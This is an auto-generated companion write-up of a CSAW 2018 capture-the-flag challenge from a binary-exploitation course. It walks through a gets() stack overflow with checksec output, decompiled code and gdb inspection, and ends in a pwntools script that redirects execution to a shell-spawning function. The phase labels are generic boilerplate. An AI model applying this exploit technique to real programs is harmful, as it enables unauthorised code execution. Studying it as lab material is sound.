# Csaw Quals 2018 Get It

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F9233C93C2EDC0FB`
> Repository: guyinatuxedo/nightmare
> Original path: modules/05-bof_callfunction/csaw18_getit/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/05-bof_callfunction/csaw18_getit/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Csaw Quals 2018 Get It.

## Concept

Public write-up for Csaw Quals 2018 Get It.

## Objective

Reproduce the documented solution for Csaw Quals 2018 Get It and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec, file, ghidra

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file get_it
get_it: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/l, for GNU/Linux 2.6.32, BuildID[sha1]=87529a0af36e617a1cc6b9f53001fdb88a9262a2, not stripped
pwn checksec get_it
[*] '/Hackery/pod/modules/bof_callfunction/csaw18_getit/get_it'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
./get_it
Do you gets it??
15935728
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
undefined8 main(void)

{
  char input [32];
 
  puts("Do you gets it??");
  gets(input);
  return 0;
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
gef➤  disas main
Dump of assembler code for function main:
   0x00000000004005c7 :    push   rbp
   0x00000000004005c8 :    mov    rbp,rsp
   0x00000000004005cb :    sub    rsp,0x30
   0x00000000004005cf :    mov    DWORD PTR [rbp-0x24],edi
   0x00000000004005d2 :    mov    QWORD PTR [rbp-0x30],rsi
   0x00000000004005d6 :    mov    edi,0x40068e
   0x00000000004005db :    call   0x400470 
   0x00000000004005e0 :    lea    rax,[rbp-0x20]
   0x00000000004005e4 :    mov    rdi,rax
   0x00000000004005e7 :    mov    eax,0x0
   0x00000000004005ec :    call   0x4004a0 
   0x00000000004005f1 :    mov    eax,0x0
   0x00000000004005f6 :    leave  
   0x00000000004005f7 :    ret    
End of assembler dump.
gef➤  b *0x4005f1
Breakpoint 1 at 0x4005f1
gef➤  r
Starting program: /Hackery/pod/modules/bof_callfunction/csaw18_getit/get_it
Do you gets it??
15935728

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** Breakpoint 1, 0x00000000004005f1 in main ()
gef➤  i f
Stack level 0, frame at 0x7fffffffdea0:
 rip = 0x4005f1 in main; saved rip = 0x7ffff7a05b97
 Arglist at 0x7fffffffde90, args:
 Locals at 0x7fffffffde90, Previous frame's sp is 0x7fffffffdea0
 Saved registers:
  rbp at 0x7fffffffde90, rip at 0x7fffffffde98
gef➤  x/g $rbp+0x8
0x7fffffffde98:    0x00007ffff7a05b97
gef➤  search-pattern 15935728
[+] Searching '15935728' in memory
[+] In '[heap]'(0x602000-0x623000), permission=rw-
  0x602670 - 0x602678  →   "15935728"
[+] In '[stack]'(0x7ffffffde000-0x7ffffffff000), permission=rw-
  0x7fffffffde70 - 0x7fffffffde78  →   "15935728"

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
void give_shell(void)

{
  system("/bin/bash");
  return;
}

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```text
from pwn import *

target = process("./get_it")
#gdb.attach(target, gdbscript = 'b *0x4005f1')

payload = ""
payload += "0"*40 # Padding to the return address
payload += p64(0x4005b6) # Address of give_shell in least endian, will be new saved return address

# Send the payload
target.sendline(payload)

# Drop to an interactive shell to use the new shell
target.interactive()
```

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/05-bof_callfunction/csaw18_getit/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/05-bof_callfunction/csaw18_getit/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
